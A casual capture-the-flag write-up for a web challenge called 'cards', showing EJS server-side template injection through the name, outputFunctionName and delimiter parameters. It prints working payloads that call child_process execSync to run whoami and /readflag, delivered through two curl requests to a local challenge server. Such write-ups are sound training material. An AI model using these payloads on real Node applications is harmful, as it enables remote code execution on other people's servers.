# cards

lets see what you got

# the site


![alt text](image.png)

no thanks, i am *very* alone

![alt text](image-1.png)

![alt text](image-2.png)

wait look at this, we're writing and reading files

![alt text](image-4.png)

so im assuming we try get the flag.txt to be read

this is another filter problem dawg.

```javascript
if (!/^[0-9A-F]{8}-[0-9A-F]{4}-[4][0-9A-F]{3}-[89AB][0-9A-F]{3}-[0-9A-F]{12}$/i.test(template)) {
    res.status(400).send("Not a valid card id")
    return;
  }
```

this is regex but its actually pretty good so lets look somewhere else

![alt text](image-5.png)


interesting you can change what you put in name, i wonder how it's filled in

![alt text](image-6.png)

this seems like an SSTI (template injection)

so let's get a cool payload in place of our name

in this case

`GET /<uuid>?name=x&outputFunctionName=x;process.mainModule.require('child_process').execSync('whoami');var __output`

this should do the trick

it did not nevermind

i do notice something different tho and that is that you can add your own <%= %>

but it has to be always <%= name %> which ruins our chances of exploiting the template

so what we're going to do is use a different way to get the same thing

we pass delimiter as ? so that ? is processed instead of a %. like <?= thing ?> is passed properly

first we put in a proper SSTI paylooad 
```
curl -s -X POST http://localhost:1337/template \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "tmpl=<?- global.process.mainModule.require('child_process').execSync('/readflag').toString() ?>" \
  -D - -o /dev/null | grep -i location
```

then set the right delimiter while visiting it

```
curl -s "http://localhost:1337/<NEW-UUID>?name=&delimiter=%3F"
```

this is the win 

![alt text](image-7.png)


9/10 creativity, good challenge